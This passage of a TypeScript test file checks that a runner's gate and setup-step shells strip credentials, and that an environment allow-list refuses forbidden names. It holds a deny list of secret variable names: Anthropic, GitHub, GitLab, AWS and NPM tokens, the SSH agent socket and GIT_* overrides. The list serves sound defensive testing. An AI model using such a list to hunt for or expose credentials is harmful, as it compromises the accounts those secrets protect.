  const fakeSandbox: GateSandbox = { bin: "env", args: () => [], check: () => [] };
  const gateEnvOf = async (sandboxed: boolean): Promise<Map<string, string>> => {
    const runDir = join(root, "run");
    const result = await runGate(GateSpec.parse({ id: "env", cmd: "env -0" }), {
      clone: join(runDir, "clone"),
      out_root: join(runDir, "out"),
      run_dir: runDir,
      round: 1,
      sandbox: sandboxed ? fakeSandbox : null,
    });
    expect(result.status).toBe("passed");
    return new Map(
      result.output_tail
        .split("\0")
        .filter((line) => line !== "")
        .map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]),
    );
  };

  for (const sandboxed of [false, true]) {
    it(`has no runner token, Claude login, forge token, cloud key or registry login ${sandboxed ? "in" : "without"} the gate sandbox`, async () => {
      const env = await gateEnvOf(sandboxed);
      for (const name of SECRETS) expect(env.has(name), name).toBe(false);
      expect([...env.values()].filter((value) => value.includes("secret-"))).toEqual([]);
      for (const name of HIDDEN_CREDENTIALS.config_dirs) expect(env.get(name), name).toBe(join(root, "run", "no-forge"));
      expect(env.get("PATH")).toBe(process.env.PATH);
      expect(env.get("HOME")).toBe(process.env.HOME);
      expect(env.get("CI")).toBe("1");
      expect(env.get("BRT_OUT")).toBe(join(root, "run", "out", "1", "env"));
      expect(env.get("GIT_SSH_COMMAND")).toBe("/bin/false");
      expect(env.get("GIT_ASKPASS")).toBe("/bin/false");
      expect(env.has("DBUS_SESSION_BUS_ADDRESS")).toBe(false);
      for (const [name, value] of Object.entries({ ...KEPT, ...HOOK_MANAGER_ENV })) expect(env.get(name), name).toBe(value);
      for (const [name, value] of Object.entries(OUTSIDE_SANDBOX)) expect(env.get(name), name).toBe(sandboxed ? undefined : value);
    });
  }

  it("gets the same names with and without the gate sandbox, but the folders the sandbox replaces", async () => {
    const plain = [...(await gateEnvOf(false)).keys()];
    const inside = [...(await gateEnvOf(true)).keys()];
    expect(plain.filter((name) => !inside.includes(name)).sort()).toEqual(Object.keys(OUTSIDE_SANDBOX).sort());
    expect(inside.filter((name) => !plain.includes(name))).toEqual([]);
  });

  it("drops what the sandbox list does not name", () => {
    const env = gateEnv({ PATH: "/bin", HOME: "/h", FOO: "bar", AWS_PROFILE: "x", NPM_TOKEN: "t", TMPDIR: "/t" }, join(root, "run"), false);
    expect(Object.keys(env).filter((name) => !name.startsWith("GIT_")).sort()).toEqual(["HOME", "PATH", "SSH_ASKPASS", "TMPDIR", ...HIDDEN_CREDENTIALS.config_dirs].sort());
  });
});

describe("the environment of a setup step", () => {
  let root: string;
  const SECRETS = [
    "BRT_RUNNER_TOKEN",
    "BRT_HOOK_SECRET",
    "GH_TOKEN",
    "GITHUB_TOKEN",
    "GH_ENTERPRISE_TOKEN",
    "GITLAB_TOKEN",
    "GLAB_TOKEN",
    "ANTHROPIC_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "CLAUDE_CODE_OAUTH_TOKEN",
    "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY",
    "NPM_TOKEN",
    "SSH_AUTH_SOCK",
    "DBUS_SESSION_BUS_ADDRESS",
    "GIT_CONFIG_PARAMETERS",
    "GIT_SSH_COMMAND",
    "GIT_PROXY_COMMAND",
    "GIT_SSL_KEY",
    "SSH_ASKPASS",
  ];
  const KEPT = { LANG: "C.UTF-8", LC_ALL: "C", https_proxy: "http://proxy:3128", NO_PROXY: "localhost", CI: "true", GIT_CONFIG_GLOBAL: "/dev/null" };
  const OUTSIDE_SANDBOX = { TMPDIR: "/var/tmp", npm_config_cache: "/var/cache/npm", PIP_CACHE_DIR: "/var/cache/pip" };
  beforeEach(() => {
    root = realpathSync(mkdtempSync(join(tmpdir(), "brt-setup-env-")));
    mkdirSync(join(root, "run", "clone"), { recursive: true });
    for (const name of SECRETS) vi.stubEnv(name, `secret-${name}`);
    vi.stubEnv("GH_CONFIG_DIR", join(root, "gh-login"));
    for (const [name, value] of Object.entries({ ...KEPT, ...OUTSIDE_SANDBOX })) vi.stubEnv(name, value);
  });
  afterEach(() => {
    vi.unstubAllEnvs();
    rmSync(root, { recursive: true, force: true });
  });

  const place = (sandbox: ResolvedSandbox | null): StepPlace => ({ clone: join(root, "run", "clone"), run_dir: join(root, "run"), sandbox, protect: [] });
  // Confines nothing: the command runs under env with the environment the sandbox would get.
  const fakeSandbox = (): ResolvedSandbox => ({
    context: { home: root, state_dir: root, env_file: null },
    gates: { bin: "env", args: () => [], check: () => [] },
    sessions: false,
    gate_network: true,
    notes: [],
  });
  const setupEnvOf = async (sandbox: ResolvedSandbox | null): Promise<Map<string, string>> => {
    const step = { cmd: "env -0", timeout_ms: 10_000 } as RepoGates["setup"][number];
    const result = await runShell(setupShell(step, join(root, "run", "clone"), place(sandbox)));
    expect(result.exit_code).toBe(0);
    return new Map(
      result.output_tail
        .split("\0")
        .filter((line) => line !== "")
        .map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]),
    );
  };

  for (const sandboxed of [false, true]) {
    it(`has no runner token, Claude login, forge token or cloud key ${sandboxed ? "in" : "without"} the gate sandbox`, async () => {
      const env = await setupEnvOf(sandboxed ? fakeSandbox() : null);
      for (const name of SECRETS) expect(env.has(name), name).toBe(false);
      expect([...env.values()].filter((value) => value.startsWith("secret-"))).toEqual([]);
      expect(env.get("GH_CONFIG_DIR")).toBe(join(root, "run", "no-forge"));
      expect(env.get("PATH")).toBe(process.env.PATH);
      expect(env.get("HOME")).toBe(process.env.HOME);
      for (const [name, value] of Object.entries({ ...KEPT, ...HOOK_MANAGER_ENV })) expect(env.get(name), name).toBe(value);
      for (const [name, value] of Object.entries(OUTSIDE_SANDBOX)) expect(env.get(name), name).toBe(sandboxed ? undefined : value);
    });
  }

  it("gets the same names with and without the gate sandbox, but the folders the sandbox replaces", async () => {
    const plain = [...(await setupEnvOf(null)).keys()].sort();
    const inside = [...(await setupEnvOf(fakeSandbox())).keys()].sort();
    expect(plain.filter((name) => !inside.includes(name)).sort()).toEqual(Object.keys(OUTSIDE_SANDBOX).sort());
    expect(inside.filter((name) => !plain.includes(name))).toEqual([]);
  });

  for (const sandboxed of [false, true]) {
    it(`passes the names of BRT_SETUP_ENV ${sandboxed ? "in" : "without"} the gate sandbox`, async () => {
      vi.stubEnv("NPM_TOKEN", "npm-secret");
      vi.stubEnv("PIP_INDEX_URL", "https://user:pw@pypi.example/simple");
      const step = { cmd: 'echo "${NPM_TOKEN-unset} ${PIP_INDEX_URL-unset} ${UNSET_NAME-unset}"', timeout_ms: 10_000 } as RepoGates["setup"][number];
      const listed = { ...place(sandboxed ? fakeSandbox() : null), setup_env: ["NPM_TOKEN", "PIP_INDEX_URL", "UNSET_NAME"] };
      expect((await runShell(setupShell(step, listed.clone, listed))).output_tail).toBe("npm-secret https://user:pw@pypi.example/simple unset\n");
      const plain = place(sandboxed ? fakeSandbox() : null);
      expect((await runShell(setupShell(step, plain.clone, plain))).output_tail).toBe("unset unset unset\n");
    });
  }

  it("does not let BRT_SETUP_ENV replace the hook manager switches", async () => {
    vi.stubEnv("HUSKY", "1");
    const step = { cmd: 'echo "$HUSKY"', timeout_ms: 10_000 } as RepoGates["setup"][number];
    const listed = { ...place(null), setup_env: ["HUSKY"] };
    expect((await runShell(setupShell(step, listed.clone, listed))).output_tail).toBe("0\n");
  });

  it("drops what the sandbox list does not name", () => {
    expect(setupEnv({ PATH: "/bin", HOME: "/h", FOO: "bar", AWS_PROFILE: "x", TMPDIR: "/t" }, join(root, "run"), false)).toEqual({
      PATH: "/bin",
      HOME: "/h",
      TMPDIR: "/t",
      ...Object.fromEntries(HIDDEN_CREDENTIALS.config_dirs.map((name) => [name, join(root, "run", "no-forge")])),
    });
  });
});

describe("BRT_SETUP_ENV", () => {
  it("keeps valid names once, in order, and ignores empty entries", () => {
    expect(parseSetupEnvNames(" NPM_TOKEN, ,PIP_INDEX_URL,NPM_TOKEN,_X1 ")).toEqual({ names: ["NPM_TOKEN", "PIP_INDEX_URL", "_X1"], warnings: [] });
    expect(parseSetupEnvNames(undefined)).toEqual({ names: [], warnings: [] });
  });

  it("refuses the runner's and Claude Code's secrets, GIT_* and the CLI config folders by name", () => {
    const parsed = parseSetupEnvNames("BRT_RUNNER_TOKEN,BRT_HOOK_SECRET,CLAUDE_CODE_OAUTH_TOKEN,ANTHROPIC_API_KEY,ANTHROPIC_BASE_URL,GIT_CONFIG_PARAMETERS,GH_CONFIG_DIR,OK");
    expect(parsed.names).toEqual(["OK"]);
    expect(parsed.warnings).toEqual([
      "BRT_SETUP_ENV never passes these names to setup steps: BRT_RUNNER_TOKEN, BRT_HOOK_SECRET, CLAUDE_CODE_OAUTH_TOKEN, ANTHROPIC_API_KEY, ANTHROPIC_BASE_URL, GIT_CONFIG_PARAMETERS, GH_CONFIG_DIR",
    ]);
  });

  it("refuses every forge and tracker token, the ssh agent and the session bus", () => {
    const names = [
      ...HIDDEN_CREDENTIALS.token_vars,
      ...HIDDEN_CREDENTIALS.env_prefixes.map((prefix) => `${prefix}ANY`),
      ...Object.keys(HIDDEN_CREDENTIALS.set_vars),
      "GH_TOKEN",
      "GITLAB_ACCESS_TOKEN",
      "OAUTH_TOKEN",
      "TWG_SITE",
      "DBUS_SESSION_BUS_ADDRESS",
      "SSH_AUTH_SOCK",
      "SSH_ASKPASS",
    ];
    expect(parseSetupEnvNames(names.join(",")).names).toEqual([]);
  });

  it("ignores entries that are not variable names and does not print them", () => {
    const parsed = parseSetupEnvNames("npm_token,NPM_TOKEN=abc123,1ABC,A-B,OK");
    expect(parsed.names).toEqual(["OK"]);
    expect(parsed.warnings).toEqual(["BRT_SETUP_ENV names that are not variable names (A-Z, 0-9, _) are ignored: 4 entries"]);
  });

  it("names the listed variables that only the env file sets", () => {
    expect(setupEnvOnlyInFile(["A", "B", "C"], { A: "1" }, { A: "2", B: "3" })).toEqual(["B"]);
  });
});
